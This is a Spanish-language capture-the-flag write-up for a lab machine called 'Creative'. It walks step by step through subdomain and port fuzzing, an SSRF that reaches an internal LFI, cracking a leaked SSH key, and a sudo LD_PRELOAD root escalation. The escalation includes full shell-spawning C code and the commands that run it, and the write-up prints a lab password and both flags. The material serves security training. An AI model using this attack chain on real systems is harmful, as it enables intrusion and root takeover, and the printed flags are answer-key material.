
# Enumeración con Nmap

Comenzamos con la fase de escaneo de puertos usando la herramienta `nmap`:

```bash
nmap -p- --open -n -Pn -T4 --min-rate 8000 -sVC -sS <HOST> -oN <name> -vvv
```

Podemos ver que los puertos abiertos son `22/ssh` y `80/http`:

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Ahora usamos la herramienta `whatweb` para obtener más información:

```bash
whatweb <HOST>
```

El escaneo devuelve un error porque el objetivo usa un dominio.
Al ejecutar `whatweb` con el dominio, no encontramos nada particularmente relevante:

```
http://creative.thm [200 OK] Bootstrap, Country[RESERVED][ZZ], Email[info@example.com,info@website.com], Frame, HTML5, HTTPServer[Ubuntu Linux][nginx/1.18.0 (Ubuntu)], IP[10.10.134.13], JQuery[3.4.1], Meta-Author[Devcrud], PasswordField, Script, Title[Creative Studio | Free Bootstrap 4.3.x template], YouTube, nginx[1.18.0]
```

Al inspeccionar el servicio HTTP, encontramos una página web:

<img src="/budahacksecurity/uploads/md_images/creativo/creativo.png" style="max-width:100%; border-radius:8px;">

---

# Enumeración de Directorios (FFUF)

Usamos la herramienta `ffuf` para buscar directorios ocultos:

```bash
ffuf -u http://creative.thm/FUZZ -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-lowercase-2.3-big.txt -t 200
```

Solo encontramos el directorio oculto `assets`, pero no contiene nada relevante.
A continuación, procedemos con la **enumeración de subdominios**:

```bash
ffuf -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -u http://creative.thm -H "HOST:FUZZ.creative.thm" -fw 6
```

Descubrimos el subdominio `beta`.
Lo agregamos a `/etc/hosts` y revisamos su contenido.

Observamos una página en `beta.creative.thm`, que sugiere una posible vulnerabilidad de **SSRF (Server-Side Request Forgery)**.

<img src="/budahacksecurity/uploads/md_images/creativo/creativo2.png" style="max-width:100%; border-radius:8px;">

Al acceder a `http://127.0.0.1`, somos redirigidos a la página principal de "Creativo".
Realizaremos un ataque de fuerza bruta para identificar posibles puertos internos usando `ffuf`.

Primero, generamos una lista de puertos:

```bash
seq 65535 > puertos.txt
```

Luego ejecutamos el ataque:

```bash
ffuf -w puertos.txt -u http://beta.creative.thm -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "url=http://127.0.0.1:FUZZ" -fw 3
```

Resultado:

```
80
1337
```

En el puerto `1337`, encontramos un servidor oculto que contiene una vulnerabilidad de **LFI (Local File Inclusion)**.

<img src="/budahacksecurity/uploads/md_images/creativo/creativo3.png" style="max-width:100%; border-radius:8px;">

---

# Explotación de LFI

Explotando la vulnerabilidad LFI, descubrimos un usuario llamado `saad` y obtenemos acceso a su archivo `id_rsa`.

<img src="/budahacksecurity/uploads/md_images/creativo/creativo5.png" style="max-width:100%; border-radius:8px;">

El archivo `id_rsa` está protegido con una contraseña.
Usamos `ssh2john` para generar un hash y `john the ripper` para crackearlo:

```bash
ssh2john id_rsa > passwd.txt
john --wordlist=/usr/share/wordlists/rockyou.txt passwd.txt
```

Obtenemos la contraseña: `sweetness`.

Con esta contraseña, podemos acceder al servidor como `saad` vía SSH.

---

# Acceso Inicial

Después de conectarnos como `saad`, obtenemos la primera flag:

```
9a1ce90a7653d74ab98630b47b8b4a84
```

---

# Escalada de Privilegios (LD_PRELOAD)

Al revisar el `.bash_history`, encontramos la contraseña de `saad`:

```
saad:MyStrongestPasswordYet$4291
```

Ejecutamos el comando `sudo -l` y descubrimos que podemos escalar privilegios usando **LD_PRELOAD**.

Seguimos estos pasos.

Primero, nos movemos a `/tmp` y creamos un archivo C con el siguiente código:

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/sh");
}
```

A continuación, compilamos el archivo:

```bash
gcc -fPIC -shared -o name.so name.c -nostartfiles
```

Verificamos que se haya creado correctamente:

```bash
ls -la name.so
```

Finalmente, ejecutamos el exploit usando `ping`:

```bash
sudo LD_PRELOAD=/tmp/name.so ping
```

---

# Acceso Root

Con privilegios elevados, obtenemos la flag final:

```
992bfd94b90da48634aed182aae7b99f
```

---

# Conclusión

Completamos exitosamente la máquina realizando **enumeración, explotación y escalada de privilegios**, obteniendo finalmente ambas flags.
